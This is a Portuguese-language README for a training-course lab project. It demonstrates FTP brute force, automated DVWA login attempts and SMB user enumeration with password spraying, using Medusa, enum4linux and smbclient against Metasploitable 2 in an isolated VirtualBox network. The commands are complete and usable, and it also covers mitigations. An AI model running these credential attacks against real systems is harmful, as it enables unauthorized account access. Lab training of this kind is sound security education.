# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Desafio de Projeto da **DIO** — trilha de Cibersegurança / AWS, módulo "Segurança da Informação".

> ⚠️ **Aviso de uso responsável:** todo o procedimento abaixo foi executado em **laboratório controlado e isolado**, com rede interna (host-only) no VirtualBox, usando o **Metasploitable 2** e o **DVWA** — ambientes criados propositalmente para serem vulneráveis e usados em treinamentos de segurança. Técnicas de força bruta e enumeração de credenciais **só podem ser aplicadas em sistemas próprios ou com autorização explícita**. Usar essas técnicas contra sistemas de terceiros sem permissão é crime (Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Art. 154-A do Código Penal).

## 🎯 Objetivo

Implementar, documentar e compartilhar um projeto prático com **Kali Linux** e a ferramenta **Medusa**, contra ambientes vulneráveis (**Metasploitable 2** e **DVWA**), simulando três cenários de ataque de força bruta e exercitando medidas de prevenção:

1. **FTP** — brute force clássico de usuário/senha;
2. **DVWA (formulário web)** — automação de tentativas de login via HTTP;
3. **SMB** — enumeração de usuários seguida de *password spraying*.

## 📁 Estrutura do repositório

```
.
├── README.md
├── scripts/
│   ├── 1_ftp_bruteforce.sh
│   ├── 2_dvwa_web_bruteforce.sh
│   └── 3_smb_password_spray.sh
├── wordlists/
│   ├── usuarios.txt
│   ├── senhas.txt
│   └── senhas_spray.txt
└── images/
    └── (capturas de tela da execução de cada cenário)
```

## 🧰 Ambiente

| Componente | Função |
|---|---|
| **Kali Linux** | VM atacante, com Medusa, Nmap, enum4linux e smbclient |
| **Metasploitable 2** | VM alvo intencionalmente vulnerável (FTP e SMB) |
| **DVWA** (Damn Vulnerable Web Application) | Aplicação web vulnerável, usada para o cenário de formulário de login |
| **VirtualBox** | Virtualização das três máquinas, em **rede interna / host-only** (isolada da internet e da rede do host) |

### Preparação

```bash
# Testar conectividade
ping -c 4 <IP_do_Metasploitable2>
ping -c 4 <IP_do_DVWA>

# Mapear portas e serviços abertos
nmap -sV <IP_do_Metasploitable2>
```

## 🧪 Cenário 1 — Brute Force em FTP

Script: [`scripts/1_ftp_bruteforce.sh`](scripts/1_ftp_bruteforce.sh)

```bash
medusa -h <IP_do_Metasploitable2> \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4
```

O Medusa testa, em paralelo, todas as combinações usuário × senha contra o serviço FTP (porta 21) e reporta `ACCOUNT FOUND` quando uma autenticação é aceita. A validação final é feita conectando manualmente com `ftp <IP>` e logando com a credencial encontrada.

## 🧪 Cenário 2 — Automação de tentativas no formulário de login (DVWA)

Script: [`scripts/2_dvwa_web_bruteforce.sh`](scripts/2_dvwa_web_bruteforce.sh)

Passos:
1. Acessar o DVWA e ajustar o nível de segurança para **low** (em "DVWA Security"), para fins didáticos.
2. Inspecionar o formulário de login (DevTools → Network) para confirmar os campos do POST (`username`, `password`) e a mensagem exibida em login inválido (`Login failed`).
3. Rodar o módulo `web-form` do Medusa:

```bash
medusa -h <IP_do_DVWA> \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/login.php" \
       -m FORM-DATA:"post?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Login failed" \
       -t 4
```

O `DENY-SIGNAL` é o texto que aparece na página quando o login falha — é assim que o Medusa diferencia tentativa aceita de rejeitada em um formulário web (diferente de FTP/SMB, que têm resposta de autenticação padronizada pelo protocolo).

## 🧪 Cenário 3 — Enumeração SMB + Password Spraying

Script: [`scripts/3_smb_password_spray.sh`](scripts/3_smb_password_spray.sh)

1. **Enumeração** de usuários e compartilhamentos via SMB:

```bash
smbclient -L //<IP_do_Metasploitable2>/ -N
enum4linux -U <IP_do_Metasploitable2>
```

2. Os nomes de usuário encontrados são salvos em `usuarios_smb_enumerados.txt`.

3. **Password spraying**: em vez de testar muitas senhas por usuário (o que gera bloqueio de conta), testa-se **poucas senhas comuns contra todos os usuários** (`wordlists/senhas_spray.txt`):

```bash
medusa -h <IP_do_Metasploitable2> \
       -U usuarios_smb_enumerados.txt \
       -p "Password1" \
       -M smbnt
```

4. **Validação manual** do acesso obtido:

```bash
smbclient //<IP_do_Metasploitable2>/<compartilhamento> -U <usuario>%<senha>
```

## ⚠️ Limitações e cuidados com falsos positivos

- **Bloqueio de conta (account lockout):** em sistemas reais, muitas tentativas seguidas travam a conta — por isso o password spraying (poucas senhas, muitos usuários) é preferido ao brute force tradicional em ambientes corporativos.
- **Falsos positivos em formulários web:** páginas com mensagens de erro genéricas, redirecionamentos ou captchas podem confundir o `DENY-SIGNAL` do Medusa — sempre validar manualmente qualquer credencial "encontrada".
- **Rate limiting e WAFs** em aplicações web modernas dificultam ataques automatizados simples como os simulados aqui.
- O FTP e o SMB usados no Metasploitable 2 são propositalmente antigos e mal configurados; em ambientes reais, protocolos atualizados e MFA reduzem bastante essa superfície de ataque.

## ✅ Medidas de mitigação recomendadas

- Senhas fortes e únicas + gerenciador de senhas;
- MFA em todos os serviços expostos, inclusive internos (SMB, FTP);
- Bloqueio de conta / rate limiting após tentativas falhas, com alertas (SIEM);
- Desativar protocolos legados (FTP sem TLS, SMBv1) e segmentar a rede;
- Em aplicações web: captcha, limitação de tentativas por IP e políticas de senha forte;
- Auditorias periódicas de contas, permissões e compartilhamentos.

## 🎓 Objetivos de aprendizagem alcançados

- Compreensão prática de ataques de força bruta em três superfícies diferentes: FTP, aplicação web e SMB;
- Uso do Kali Linux e do Medusa para auditoria de segurança em ambiente controlado;
- Diferença entre brute force tradicional e password spraying, e por que a segunda abordagem é mais furtiva;
- Importância da validação manual de qualquer resultado de ferramenta automatizada (evitar falso positivo);
- Documentação técnica estruturada de um projeto de segurança, usando o GitHub como portfólio.

## 📸 Evidências

Capturas de tela da execução de cada cenário (Nmap, Medusa encontrando credenciais, validação de acesso) estão na pasta [`/images`](images).

## 🔗 Tecnologias e ferramentas utilizadas

`Kali Linux` · `Metasploitable 2` · `DVWA` · `Medusa` · `smbclient` · `enum4linux` · `Nmap` · `VirtualBox`

---
Projeto desenvolvido como parte da trilha **Segurança Cibernética na AWS** da [DIO](https://www.dio.me/).
